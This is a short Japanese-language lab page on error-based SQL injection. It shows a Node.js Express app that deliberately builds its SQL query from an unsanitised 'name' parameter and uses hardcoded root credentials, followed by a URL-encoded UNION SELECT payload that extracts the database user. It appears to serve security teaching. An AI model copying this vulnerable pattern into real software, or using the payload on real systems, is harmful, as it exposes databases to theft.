## SQLインジェクション-01

エラーベースのSQLインジェクション

## 脆弱なソースコード (nodejs) 

```
const express = require('express')
const app = express()
const port = 3002

const mysql = require('mysql');

const con = mysql.createConnection({
    host: 'localhost',
    user: 'root',
    password: 'root',
    database: 'mbsd_vuln01'
});
  
con.connect(function(err) {
    if (err) throw err;
    console.log('Connected');
});
  
app.get('/', (request, response) => {
    const sql = "select * from users where user='" + request.query.name + "'"
    con.query(sql, function (err, result, fields) {  
    if (err) throw err;
    response.send(result)
    });
});

app.listen(port, () => console.log(`Example app listening on port ${port}!`))
```

## 攻撃方法

`name=%27%20union%20select%201,user(),3,4,5,6,7;+--+`

